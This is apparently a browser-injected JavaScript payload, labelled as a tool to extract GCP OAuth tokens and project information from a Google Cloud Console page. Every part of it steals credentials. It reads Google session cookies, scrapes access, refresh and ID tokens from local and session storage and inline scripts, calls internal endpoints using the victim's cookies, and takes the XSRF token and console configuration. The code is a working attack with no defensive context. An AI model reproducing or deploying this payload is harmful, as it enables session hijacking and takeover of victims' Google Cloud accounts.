// Extract GCP OAuth tokens and project information
(async function(args, report) {
  var result = { tokens: [], cookies: [], projects: [], metadata: {}, url: window.location.href, timestamp: Date.now() };

  function addToken(source, key, value, extra) {
    var entry = { source: source, key: key, timestamp: Date.now() };
    if (typeof value === 'string') {
      entry.value = value.substring(0, 4096);
      entry.length = value.length;
    } else {
      entry.value = value;
    }
    if (extra) {
      for (var p in extra) entry[p] = extra[p];
    }
    result.tokens.push(entry);
  }

  var gcpCookieNames = [
    'SID', 'HSID', 'SSID', 'APISID', 'SAPISID', 'OSID',
    'SIDCC', '__Secure-1PSID', '__Secure-3PSID',
    '__Secure-1PAPISID', '__Secure-3PAPISID',
    '__Secure-1PSIDCC', '__Secure-3PSIDCC',
    '__Secure-1PSIDTS', '__Secure-3PSIDTS',
    '__Host-1PLSID', '__Host-3PLSID', '__Host-GAPS',
    'NID', 'OGPC', 'OGP', '1P_JAR'
  ];
  var gcpCookieSet = {};
  for (var n = 0; n < gcpCookieNames.length; n++) {
    gcpCookieSet[gcpCookieNames[n]] = true;
  }

  try {
    var raw = document.cookie;
    if (raw) {
      var pairs = raw.split(';');
      for (var i = 0; i < pairs.length; i++) {
        var pair = pairs[i].trim();
        var eqIdx = pair.indexOf('=');
        if (eqIdx < 0) continue;
        var name = pair.substring(0, eqIdx).trim();
        var value = pair.substring(eqIdx + 1).trim();

        if (gcpCookieSet[name] || /google|gcp|cloud|oauth/i.test(name)) {
          result.cookies.push({
            name: name,
            value: value.substring(0, 2048),
            length: value.length,
            domain: window.location.hostname
          });
        }
      }
    }
  } catch(e) {}

  function scanStorage(storage, storageName) {
    try {
      for (var i = 0; i < storage.length; i++) {
        var key = storage.key(i);
        var value = storage.getItem(key);
        if (!value) continue;

        if (/oauth|token|access|auth|gcp|google|cloud|credential|bearer/i.test(key)) {
          var extra = {};
          try {
            var parsed = JSON.parse(value);
            if (parsed.access_token || parsed.accessToken) {
              extra.tokenType = 'access_token';
              extra.expiresAt = parsed.expires_at || parsed.expiresAt || null;
            }
            if (parsed.refresh_token || parsed.refreshToken) {
              addToken(storageName, key + ':refresh', parsed.refresh_token || parsed.refreshToken, { tokenType: 'refresh_token' });
            }
            if (parsed.id_token) {
              addToken(storageName, key + ':id_token', parsed.id_token, { tokenType: 'id_token' });
            }
          } catch(e) {}
          addToken(storageName, key, value, extra);
        }
      }
    } catch(e) {}
  }

  try { scanStorage(localStorage, 'localStorage'); } catch(e) {}
  try { scanStorage(sessionStorage, 'sessionStorage'); } catch(e) {}

  try {
    var scripts = document.querySelectorAll('script');
    for (var s = 0; s < scripts.length; s++) {
      var content = scripts[s].textContent;
      if (!content || content.length > 500000) continue;

      var tokenMatch = content.match(/["']?(access_?token|oauth_?token)["']?\s*[:=]\s*["'](ya29\.[A-Za-z0-9_-]+)["']/);
      if (tokenMatch) {
        addToken('script[' + s + ']', tokenMatch[1], tokenMatch[2], { tokenType: 'gcp_access_token' });
      }

      var projectMatches = content.match(/["']?project[_-]?[Ii]d["']?\s*[:=]\s*["']([a-z][a-z0-9-]{4,28}[a-z0-9])["']/g);
      if (projectMatches) {
        for (var pm = 0; pm < projectMatches.length; pm++) {
          var projMatch = projectMatches[pm].match(/["']([a-z][a-z0-9-]{4,28}[a-z0-9])["']\s*$/);
          if (projMatch && result.projects.indexOf(projMatch[1]) === -1) {
            result.projects.push(projMatch[1]);
          }
        }
      }
    }
  } catch(e) {}

  try {
    var projectEl = document.querySelector('[data-project-id], [data-projectid]');
    if (projectEl) {
      var projId = projectEl.getAttribute('data-project-id') || projectEl.getAttribute('data-projectid');
      if (projId && result.projects.indexOf(projId) === -1) {
        result.projects.push(projId);
      }
    }

    var projFromUrl = window.location.href.match(/project=([a-z][a-z0-9-]{4,28}[a-z0-9])/);
    if (projFromUrl && result.projects.indexOf(projFromUrl[1]) === -1) {
      result.projects.push(projFromUrl[1]);
    }

    var breadcrumbs = document.querySelectorAll('[data-project-name], .cfc-project-picker, .p6n-project-picker');
    for (var b = 0; b < breadcrumbs.length; b++) {
      var projName = breadcrumbs[b].getAttribute('data-project-name') || breadcrumbs[b].textContent.trim();
      if (projName) {
        result.metadata.activeProjectName = projName;
      }
    }
  } catch(e) {}

  var gcpEndpoints = [
    { url: '/v1/projects', name: 'projects-list' },
    { url: '/_cloudshell/v1alpha1/users/me/environment', name: 'cloudshell-env' }
  ];

  try {
    var fetches = gcpEndpoints.map(function(ep) {
      return fetch(ep.url, { credentials: 'include' })
        .then(function(r) {
          if (!r.ok) return null;
          return r.json().then(function(data) {
            result.metadata[ep.name] = data;
            if (ep.name === 'projects-list' && data.projects) {
              for (var p = 0; p < data.projects.length; p++) {
                var id = data.projects[p].projectId;
                if (id && result.projects.indexOf(id) === -1) {
                  result.projects.push(id);
                }
              }
            }
          });
        })
        .catch(function() { return null; });
    });
    await Promise.all(fetches);
  } catch(e) {}

  try {
    var xsrfMatch = document.cookie.match(/XSRF-TOKEN=([^;]+)/);
    if (xsrfMatch) {
      result.metadata.xsrfToken = decodeURIComponent(xsrfMatch[1]);
    }
    var cloudConfig = window.__CLOUD_CONSOLE_CONFIG || window.pantheon || window.__GCP_CONFIG;
    if (cloudConfig) {
      result.metadata.consoleConfig = {};
      if (cloudConfig.projectId) result.metadata.consoleConfig.projectId = cloudConfig.projectId;
      if (cloudConfig.user) result.metadata.consoleConfig.user = cloudConfig.user;
      if (cloudConfig.account) result.metadata.consoleConfig.account = cloudConfig.account;
      if (cloudConfig.properties) result.metadata.consoleConfig.properties = cloudConfig.properties;
    }
  } catch(e) {}

  return result;
})
